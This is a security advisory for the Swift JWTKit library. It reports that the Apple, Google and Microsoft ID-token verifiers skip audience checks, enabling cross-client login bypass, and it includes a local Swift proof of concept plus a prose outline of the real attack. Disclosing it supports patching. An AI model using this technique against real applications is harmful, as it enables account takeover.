---
id: "ghsa-gxx9-vxm7-hgrq"
title: "GHSA-gxx9-vxm7-hgrq: JWTKit: Missing aud validation in Apple/Google/Microsoft identity tokens can enable cross-client authentication bypass"
aliases:
  - "GHSA-gxx9-vxm7-hgrq"
  - "CVE-2026-142551"
order: 79738797
ghsa:
  id: "GHSA-gxx9-vxm7-hgrq"
  severity: "HIGH"
  published: "2026-12-02T21:55:43Z"
  modified: "2026-12-02T21:55:43Z"
  ecosystems:
    - "SwiftURL"
  packages:
    - "github.com/vapor/jwt-kit"
  cwes:
    - "CWE-287"
    - "CWE-345"
---

# GHSA-gxx9-vxm7-hgrq: JWTKit: Missing aud validation in Apple/Google/Microsoft identity tokens can enable cross-client authentication bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-gxx9-vxm7-hgrq |
| Aliases | CVE-2026-142551 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-287](https://cwe.mitre.org/data/definitions/287.html), [CWE-345](https://cwe.mitre.org/data/definitions/345.html) |
| Published | 2026-12-02T21:55:43Z |
| Modified | 2026-12-02T21:55:43Z |
| Reviewed by GitHub | 2026-12-02T21:55:43Z |
| Published by NVD | 2026-12-02T21:18:16Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| SwiftURL | github.com/vapor/jwt-kit | introduced 4.0.0, fixed 5.8.0 | \<= 5.7.1 |

## Details

##### Summary

`AppleIdentityToken`, `GoogleIdentityToken`, and `MicrosoftIdentityToken` validate a signed ID token's issuer and expiry, but do not validate that the `aud` claim is intended for the current application.

This allows cross-client ID token reuse when an application relies on JWTKit's built-in vendor token verification as complete authentication. An attacker can obtain a legitimate Apple/Google/Microsoft ID token for an attacker-controlled OAuth/OIDC client and submit it to a different application using the same provider keys. JWTKit accepts the token even though its `aud` identifies the attacker's client, not the victim application.

The exact account-level impact depends on how the application maps provider identities, but the security boundary is already broken once a token issued for another relying party is accepted as a verified login token.

##### Details

`JWTSigner.verify()` verifies the JWS signature and then automatically calls the payload's `verify(using:)` method:

- `Sources/JWTKit/JWTSigner.swift:33-39`

```swift
guard try algorithm.verify(signature, signs: data) else {
    throw JWTError.signatureVerificationFailed
}

let (_, payload, _) = try parser.parse(token, as: Payload.self)
try await payload.verify(using: algorithm)
```

For the vendor ID token payload types, `verify(using:)` does not check `audience`:

- `Sources/JWTKit/Vendor/AppleIdentityToken.swift:85-90` checks only `iss` and `exp`
- `Sources/JWTKit/Vendor/GoogleIdentityToken.swift:139-148` checks only `iss`, `sub` length, and `exp`
- `Sources/JWTKit/Vendor/MicrosoftIdentityToken.swift:149-158` checks only `tid`/`iss` consistency and `exp`

The audience fields are decoded and documented as security-relevant, but are never enforced:

- Apple: `audience` is documented as the application's `client_id`
- Google: `audience` is documented as one of the application's OAuth client IDs
- Microsoft: `audience` is documented as the app's Application ID, with a comment saying: "Your app should validate this value, and reject the token if the value does not match."

This is also inconsistent with the existing Firebase vendor token implementation. `FirebaseAuthIdentityToken.verify(using:)` derives the Firebase project ID from `audience` and requires `issuer == "https://securetoken.google.com/<projectId>"` (`Sources/JWTKit/Vendor/FirebaseAuthIdentityToken.swift:122-136`). That shows JWTKit already treats audience binding as part of safe vendor-token verification for at least one provider.

[OpenID Connect Core ID Token validation](https://openid.net/specs/openid-connect-core-1_0.html#IDTokenValidation) requires the relying party to validate that the `aud` claim contains its own `client_id`. A valid provider signature only proves that the provider issued the token for some client. It does not prove that the token was issued for this application.

##### PoC

This PoC uses a local HMAC key only to avoid needing live Apple/Google/Microsoft credentials. The cryptographic signature is not the vulnerable part; the relevant behavior is that after a valid signature, JWTKit's real `verify(using:)` implementation accepts tokens with attacker-controlled `aud` values. `JWTSigner.verify()` invokes `payload.verify(using:)` after signature verification regardless of which JWT algorithm verified the signature.

Create a temporary SwiftPM executable depending on the local `jwt-kit` checkout and run this code:

```swift
import JWTKit
import Foundation

@main
struct PoC {
    static func main() async throws {
        let keys = JWTKeyCollection()
        await keys.add(hmac: "secret", digestAlgorithm: .sha256)

        let apple = AppleIdentityToken(
            issuer: "https://appleid.apple.com",
            audience: "com.attacker.app",
            expires: .init(value: Date().addingTimeInterval(3600)),
            issuedAt: .init(value: Date()),
            subject: "victim-apple-sub"
        )
        let appleJWT = try await keys.sign(apple)
        _ = try await keys.verify(appleJWT, as: AppleIdentityToken.self)
        print("Apple token accepted with aud=com.attacker.app")

        let wrongIssuer = AppleIdentityToken(
            issuer: "https://attacker.example",
            audience: "com.attacker.app",
            expires: .init(value: Date().addingTimeInterval(3600)),
            issuedAt: .init(value: Date()),
            subject: "victim-apple-sub"
        )
        let wrongIssuerJWT = try await keys.sign(wrongIssuer)
        do {
            _ = try await keys.verify(wrongIssuerJWT, as: AppleIdentityToken.self)
            fatalError("Apple token with wrong issuer was unexpectedly accepted")
        } catch {
            print("Apple wrong-issuer control was rejected")
        }

        let google = GoogleIdentityToken(
            issuer: "https://accounts.google.com",
            subject: "victim-google-sub",
            audience: "attacker-client.apps.googleusercontent.com",
            authorizedPresenter: "attacker-client.apps.googleusercontent.com",
            issuedAt: .init(value: Date()),
            expires: .init(value: Date().addingTimeInterval(3600))
        )
        let googleJWT = try await keys.sign(google)
        _ = try await keys.verify(googleJWT, as: GoogleIdentityToken.self)
        print("Google token accepted with attacker client audience")

        let tenant = "11111111-2222-3333-4444-555555555555"
        let microsoft = MicrosoftIdentityToken(
            audience: "00000000-1111-2222-3333-444444444444",
            issuer: .init(value: "https://login.microsoftonline.com/\(tenant)/v2.0"),
            issuedAt: .init(value: Date()),
            identityProvider: nil,
            notBefore: .init(value: Date()),
            expires: .init(value: Date().addingTimeInterval(3600)),
            codeHash: nil,
            accessTokenHash: nil,
            preferredUsername: "victim@example.com",
            email: nil,
            name: nil,
            nonce: nil,
            objectId: "victim-object-id",
            roles: nil,
            subject: "victim-ms-sub",
            tenantId: .init(value: tenant),
            uniqueName: nil,
            version: "2.0"
        )
        let microsoftJWT = try await keys.sign(microsoft)
        _ = try await keys.verify(microsoftJWT, as: MicrosoftIdentityToken.self)
        print("Microsoft token accepted with attacker app audience")
    }
}
```

Expected result: all three wrong-audience `verify` calls succeed, while the wrong-issuer control is rejected. This shows that vendor claim verification is running, but audience validation is missing. If the `aud` claim were enforced against the current application's configured client ID, each wrong-audience token should be rejected.

In a real attack, the attacker does not forge provider signatures. They register their own OAuth/OIDC client, get the real provider to issue a valid ID token with `aud` set to that attacker client, then submit that token to a different application that uses JWTKit's vendor token type for login.

##### Impact

Applications are impacted if they use `JWTKeyCollection.verify(..., as: AppleIdentityToken.self)`, `GoogleIdentityToken.self`, or `MicrosoftIdentityToken.self` as the authentication decision and do not perform a separate manual `audience.verifyIntendedAudience(...)` check.

For those applications, a token issued for the attacker's client can be accepted by the victim application as long as issuer, signature, and expiry are valid. Depending on the provider and the application's account-linking logic, this can become authentication bypass or account takeover. Applications that already perform their own explicit audience check are not vulnerable through this issue.

##### Suggested fix

The vendor token verification APIs need an expected audience from the caller. Possible fixes:

1. Add provider-specific verifier/configuration APIs that require the expected client ID/application ID and validate `aud` before returning a verified payload.
2. Add tests asserting that Apple, Google, and Microsoft tokens with a valid signature but wrong `aud` are rejected by the recommended verification path.
3. For Google/OIDC multi-audience tokens, also follow the `azp` validation rules when applicable.

At minimum, the safe path should make it difficult to receive an `AppleIdentityToken`, `GoogleIdentityToken`, or `MicrosoftIdentityToken` from JWTKit verification without binding it to the caller's configured audience.

## References

- WEB: <https://github.com/vapor/jwt-kit/security/advisories/GHSA-gxx9-vxm7-hgrq>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-142551>
- WEB: <https://github.com/vapor/jwt-kit/commit/a1551090db2a3bd86f0482622e2d201c199e75ad>
- PACKAGE: <https://github.com/vapor/jwt-kit>
- WEB: <https://github.com/vapor/jwt-kit/releases/tag/5.8.0>
